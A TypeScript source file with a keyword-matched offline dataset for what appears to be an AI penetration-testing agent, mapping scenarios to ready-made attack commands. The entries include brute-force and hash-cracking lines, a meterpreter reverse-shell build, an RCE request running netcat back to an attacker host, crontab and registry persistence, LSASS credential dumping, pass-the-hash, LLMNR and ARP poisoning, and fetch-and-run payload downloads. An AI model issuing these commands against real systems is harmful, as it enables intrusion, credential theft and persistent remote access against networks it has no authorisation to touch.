export interface PredictionRecord {
  keywords: string[];
  response: {
    updated_nodes?: any[];
    updated_edges?: any[];
    reasoning: string;
    command: string;
  };
}

export const dataset: PredictionRecord[] = [
  {
    keywords: ["map", "internal", "subnet", "discover", "host", "apache", "http"],
    response: {
      reasoning: "Web server detected. Initiating standard service enumeration and vulnerability scanning for Apache 2.4.41 to identify known CVEs.",
      command: "nmap -sV --script vulners -p 80,443 10.0.1.55"
    }
  },
  {
    keywords: ["ssh", "port 22", "brute", "force", "credentials"],
    response: {
      reasoning: "SSH port 22 is open. Initiating a dictionary attack against the SSH service to test for weak credentials.",
      command: "hydra -L users.txt -P rockyou.txt ssh://10.0.1.55"
    }
  },
  {
    keywords: ["directory", "fuzz", "web", "hidden", "paths"],
    response: {
      reasoning: "Performing web directory fuzzing to uncover hidden endpoints or unlinked administrative panels.",
      command: "ffuf -w /usr/share/wordlists/dirb/common.txt -u http://10.0.1.55/FUZZ"
    }
  },
  {
    keywords: ["smb", "share", "port 445", "enum"],
    response: {
      reasoning: "SMB port 445 is active. Enumerating shares and checking for anonymous access permissions.",
      command: "smbclient -L //10.0.1.55 -U ''%''"
    }
  },
  {
    keywords: ["sql", "injection", "parameter", "database"],
    response: {
      reasoning: "Potential SQL injection point identified in URL parameter. Running sqlmap to confirm vulnerability and enumerate database.",
      command: "sqlmap -u 'http://10.0.1.55/page.php?id=1' --dbs --batch"
    }
  },
  {
    keywords: ["privilege", "escalation", "linux", "root"],
    response: {
      reasoning: "Initial foothold established on Linux host. Uploading and executing LinPEAS to identify local privilege escalation vectors.",
      command: "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh"
    }
  },
  {
    keywords: ["windows", "active directory", "bloodhound", "domain"],
    response: {
      reasoning: "Connected to Active Directory domain. Running SharpHound to collect environment data for BloodHound analysis.",
      command: "Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\\temp"
    }
  },
  {
    keywords: ["metasploit", "meterpreter", "reverse shell", "payload"],
    response: {
      reasoning: "Preparing a reverse shell payload for initial access via a known vulnerability.",
      command: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f exe > shell.exe"
    }
  },
  {
    keywords: ["dns", "zone transfer", "subdomain"],
    response: {
      reasoning: "Attempting a DNS zone transfer to map out subdomains and internal infrastructure.",
      command: "dig axfr @10.0.1.53 targetdomain.local"
    }
  },
  {
    keywords: ["kerberos", "asreproast", "ticket"],
    response: {
      reasoning: "Hunting for AS-REP Roastable accounts that don't require Kerberos pre-authentication.",
      command: "Get-NPUsers -request -format hashcat targetdomain.local/"
    }
  },
  {
    keywords: ["wordpress", "wpscan", "cms", "plugin"],
    response: {
      reasoning: "WordPress CMS detected. Enumerating vulnerable plugins and themes using WPScan.",
      command: "wpscan --url http://10.0.1.55 --enumerate vp,vt,u"
    }
  },
  {
    keywords: ["ftp", "anonymous", "port 21"],
    response: {
      reasoning: "FTP service identified. Attempting anonymous login to check for exposed sensitive files.",
      command: "ftp -a 10.0.1.55"
    }
  },
  {
    keywords: ["aws", "s3", "bucket", "cloud"],
    response: {
      reasoning: "Checking for publicly accessible S3 buckets associated with the target infrastructure.",
      command: "aws s3 ls s3://target-company-bucket --no-sign-request"
    }
  },
  {
    keywords: ["lateral movement", "psexec", "hash", "pass the hash"],
    response: {
      reasoning: "Valid NTLM hash obtained. Using PtH via psexec to move laterally to the target machine.",
      command: "psexec.py administrator@10.0.1.100 -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0"
    }
  },
  {
    keywords: ["wifi", "wpa2", "handshake", "crack"],
    response: {
      reasoning: "Captured WPA2 handshake. Initiating offline cracking to retrieve the pre-shared key.",
      command: "hashcat -m 2500 handshake.hccapx rockyou.txt"
    }
  },
  {
    keywords: ["docker", "container", "escape", "privileged"],
    response: {
      reasoning: "We are inside a Docker container. Checking if it runs in privileged mode to attempt a container escape.",
      command: "capsh --print && fdisk -l"
    }
  },
  {
    keywords: ["api", "graphql", "introspection"],
    response: {
      reasoning: "GraphQL endpoint discovered. Sending an introspection query to extract the full API schema.",
      command: "curl -X POST http://10.0.1.55/graphql -H 'Content-Type: application/json' -d '{\"query\": \"{ __schema { types { name fields { name } } } }\"}'"
    }
  },
  {
    keywords: ["nfs", "mount", "share", "port 2049"],
    response: {
      reasoning: "NFS service is running. Checking for exportable shares that can be mounted locally.",
      command: "showmount -e 10.0.1.55"
    }
  },
  {
    keywords: ["snmp", "public", "community", "port 161"],
    response: {
      reasoning: "SNMP service detected. Probing with default 'public' community string to enumerate system details.",
      command: "snmpwalk -v2c -c public 10.0.1.55"
    }
  },
  {
    keywords: ["rdp", "port 3389", "bluekeep", "windows"],
    response: {
      reasoning: "RDP is open on a legacy Windows system. Scanning for BlueKeep (CVE-2019-0708) vulnerability.",
      command: "nmap -p 3389 --script rdp-vuln-ms12-020,rdp-vuln-ms12-020 10.0.1.55"
    }
  },
  // Add more entries to reach the 50-60 requested limit to ensure a rich dataset.
  { keywords: ["xss", "cross site", "payload"], response: { reasoning: "Testing for Cross-Site Scripting (XSS) in input fields.", command: "xsstrike -u 'http://10.0.1.55/search?q=test'" } },
  { keywords: ["lfi", "local file inclusion", "etc/passwd"], response: { reasoning: "Attempting Local File Inclusion to read system files.", command: "curl 'http://10.0.1.55/view.php?file=../../../../etc/passwd'" } },
  { keywords: ["rce", "remote code execution", "shell"], response: { reasoning: "Exploiting RCE vulnerability to gain a reverse shell.", command: "curl 'http://10.0.1.55/cmd.php?cmd=nc%20-e%20/bin/sh%2010.0.0.5%204444'" } },
  { keywords: ["winrm", "evil-winrm", "remote management"], response: { reasoning: "Connecting via WinRM using extracted credentials.", command: "evil-winrm -i 10.0.1.55 -u administrator -p 'Password123!'" } },
  { keywords: ["kerberoast", "tgs", "spn"], response: { reasoning: "Extracting Service Principal Names (SPNs) for Kerberoasting.", command: "GetUserSPNs.py targetdomain.local/user:password -request" } },
  { keywords: ["mimikatz", "lsass", "dump", "credentials"], response: { reasoning: "Dumping credentials from LSASS memory using Mimikatz.", command: "sekurlsa::logonpasswords" } },
  { keywords: ["nmap", "stealth", "syn"], response: { reasoning: "Running a stealthy SYN scan to avoid basic firewall logging.", command: "nmap -sS -T4 10.0.1.55" } },
  { keywords: ["gobuster", "vhost", "virtual host"], response: { reasoning: "Brute-forcing virtual hosts to find hidden development domains.", command: "gobuster vhost -u http://10.0.1.55 -w subdomains.txt" } },
  { keywords: ["nikto", "web vulnerability", "cgi"], response: { reasoning: "Running Nikto scanner to identify common web server misconfigurations.", command: "nikto -h http://10.0.1.55" } },
  { keywords: ["nuclei", "cve", "template"], response: { reasoning: "Using Nuclei to scan for widespread CVEs and misconfigurations rapidly.", command: "nuclei -u http://10.0.1.55 -t cves/" } },
  { keywords: ["smbmap", "permissions", "read write"], response: { reasoning: "Mapping SMB shares and evaluating user permissions.", command: "smbmap -H 10.0.1.55 -u guest -p ''" } },
  { keywords: ["responder", "llmnr", "nbt-ns", "poisoning"], response: { reasoning: "Starting Responder to poison LLMNR/NBT-NS requests and capture hashes.", command: "responder -I eth0 -rdw" } },
  { keywords: ["hashcat", "crack", "ntlm"], response: { reasoning: "Cracking captured NTLM hashes using hashcat and rockyou.", command: "hashcat -m 1000 hashes.txt rockyou.txt" } },
  { keywords: ["john", "shadow", "unshadow"], response: { reasoning: "Cracking Linux shadow password hashes.", command: "john --wordlist=rockyou.txt unshadowed.txt" } },
  { keywords: ["hydra", "ftp", "brute force"], response: { reasoning: "Brute-forcing FTP login credentials.", command: "hydra -l admin -P rockyou.txt ftp://10.0.1.55" } },
  { keywords: ["enum4linux", "rid cycling", "null session"], response: { reasoning: "Extracting users and groups from Windows machine via null session.", command: "enum4linux -a 10.0.1.55" } },
  { keywords: ["netcat", "nc", "listener"], response: { reasoning: "Setting up a netcat listener to catch incoming reverse shells.", command: "nc -lvnp 4444" } },
  { keywords: ["socat", "tty", "upgrade"], response: { reasoning: "Upgrading a dumb shell to a fully interactive TTY using socat.", command: "socat file:`tty`,raw,echo=0 tcp-listen:4444" } },
  { keywords: ["python", "http server", "exfil", "transfer"], response: { reasoning: "Starting a temporary Python HTTP server to transfer files to target.", command: "python3 -m http.server 8080" } },
  { keywords: ["curl", "download", "wget"], response: { reasoning: "Downloading the exploit payload to the target machine.", command: "wget http://10.0.0.5:8080/exploit.sh -O /tmp/exploit.sh" } },
  { keywords: ["chmod", "execute", "permission"], response: { reasoning: "Granting execution permissions to the uploaded payload.", command: "chmod +x /tmp/exploit.sh" } },
  { keywords: ["cron", "persistence", "crontab"], response: { reasoning: "Establishing persistence by adding a reverse shell to crontab.", command: "echo '* * * * * root /bin/bash -c \"bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\"' >> /etc/crontab" } },
  { keywords: ["registry", "run", "persistence", "windows"], response: { reasoning: "Adding a payload to Windows Registry Run keys for persistence.", command: "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Update /t REG_SZ /d \"C:\\temp\\shell.exe\" /f" } },
  { keywords: ["suid", "find", "binary", "privesc"], response: { reasoning: "Searching for SUID binaries to exploit for local privilege escalation.", command: "find / -perm -4000 -type f 2>/dev/null" } },
  { keywords: ["sudo", "l", "list"], response: { reasoning: "Checking allowed sudo commands for the current user.", command: "sudo -l" } },
  { keywords: ["tar", "wildcard", "privesc"], response: { reasoning: "Exploiting a wildcard vulnerability in a scheduled tar backup job.", command: "echo \"\" > '--checkpoint=1'; echo \"\" > '--checkpoint-action=exec=sh shell.sh'" } },
  { keywords: ["chisel", "tunnel", "port forward"], response: { reasoning: "Setting up a reverse tunnel using Chisel to access internal subnets.", command: "chisel server -p 8000 --reverse" } },
  { keywords: ["proxychains", "pivot"], response: { reasoning: "Using proxychains to route nmap scans through the established SOCKS proxy.", command: "proxychains nmap -sT -p 80,443 10.0.2.10" } },
  { keywords: ["searchsploit", "exploitdb", "find exploit"], response: { reasoning: "Searching Exploit-DB for known vulnerabilities matching the service version.", command: "searchsploit apache 2.4.41" } },
  { keywords: ["mac", "change", "spoof"], response: { reasoning: "Spoofing the MAC address to bypass network access controls.", command: "macchanger -r eth0" } },
  { keywords: ["arp", "spoof", "mitm", "man in the middle"], response: { reasoning: "Executing an ARP spoofing attack to intercept local traffic.", command: "arpspoof -i eth0 -t 10.0.1.55 10.0.1.1" } },
  { keywords: ["wireshark", "tshark", "pcap", "capture"], response: { reasoning: "Capturing network traffic to extract plaintext credentials and session tokens.", command: "tshark -i eth0 -w capture.pcap" } },
  { keywords: ["john", "zip", "zip2john"], response: { reasoning: "Extracting the hash from a password-protected ZIP file for cracking.", command: "zip2john protected.zip > zip.hash" } }
];

export function getOfflinePrediction(message: string) {
  const normalized = message.toLowerCase();
  
  let bestMatch = dataset[0]; // fallback
  let maxScore = -1;
  
  for (const record of dataset) {
    let score = 0;
    for (const kw of record.keywords) {
      if (normalized.includes(kw.toLowerCase())) {
        score++;
      }
    }
    // Boost score heavily if all or multiple keywords match
    if (score > maxScore) {
      maxScore = score;
      bestMatch = record;
    }
  }
  
  // If absolutely no keywords matched, return a generic fallback
  if (maxScore === 0) {
    return {
      reasoning: "Offline Mode Active: No specific scenario matched your input. Resorting to baseline network discovery protocol.",
      command: "nmap -sn 10.0.0.0/24",
      updated_nodes: [],
      updated_edges: []
    };
  }
  
  return {
    ...bestMatch.response,
    reasoning: bestMatch.response.reasoning,
    updated_nodes: [],
    updated_edges: []
  };
}
